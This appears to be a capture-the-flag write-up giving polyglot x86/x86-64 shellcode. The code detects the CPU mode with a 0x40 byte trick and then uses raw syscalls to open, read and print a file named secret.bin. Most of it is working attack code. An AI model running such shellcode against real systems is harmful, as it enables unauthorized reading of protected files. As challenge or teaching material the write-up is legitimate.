## Description
First, we check architecture using polyglot trick, then jump to different sections based on which architecture we're on. Then just make the appropriate syscalls to read from secret.bin. 
## Exploit

```
.intel_syntax noprefix

main:    
    # Get filename using call/pop trick
    call get_filename
    .ascii "secret.bin\0"
    
get_filename:
    # Polyglot magic architecture detection
    xor eax,eax # clear ZF
    .byte 0x40 
    jz do_64bit
    
do_32bit:
    # 32-bit syscalls
    pop rbx
    mov eax, 5             # sys_open
    xor ecx, ecx           # O_RDONLY
    xor edx, edx           # mode
    int 0x80
    
    mov ebx, eax           # fd
    mov eax, 3             # sys_read
    sub esp, 64            # buffer
    mov ecx, esp           # buffer pointer
    mov edx, 64            # count
    int 0x80
    
    mov edx, eax           # bytes_read
    mov eax, 4             # sys_write
    mov ebx, 1             # stdout
    int 0x80
    
    mov eax, 1             # sys_exit
    xor ebx, ebx
    int 0x80
    
do_64bit:
    # 64-bit syscalls
    mov rdi, [rsp]           # filename
    mov rax, 2             # sys_open
    xor rsi, rsi           # O_RDONLY
    xor rdx, rdx           # mode
    syscall
    
    mov rdi, rax           # fd
    xor rax, rax           # sys_read
    sub rsp, 64            # buffer
    mov rsi, rsp           # buffer pointer
    mov rdx, 64            # count
    syscall
    
    mov rdx, rax           # bytes_read
    mov rax, 1             # sys_write
    mov rdi, 1             # stdout
    syscall
    
    mov rax, 60            # sys_exit
    xor rdi, rdi
    syscall
```
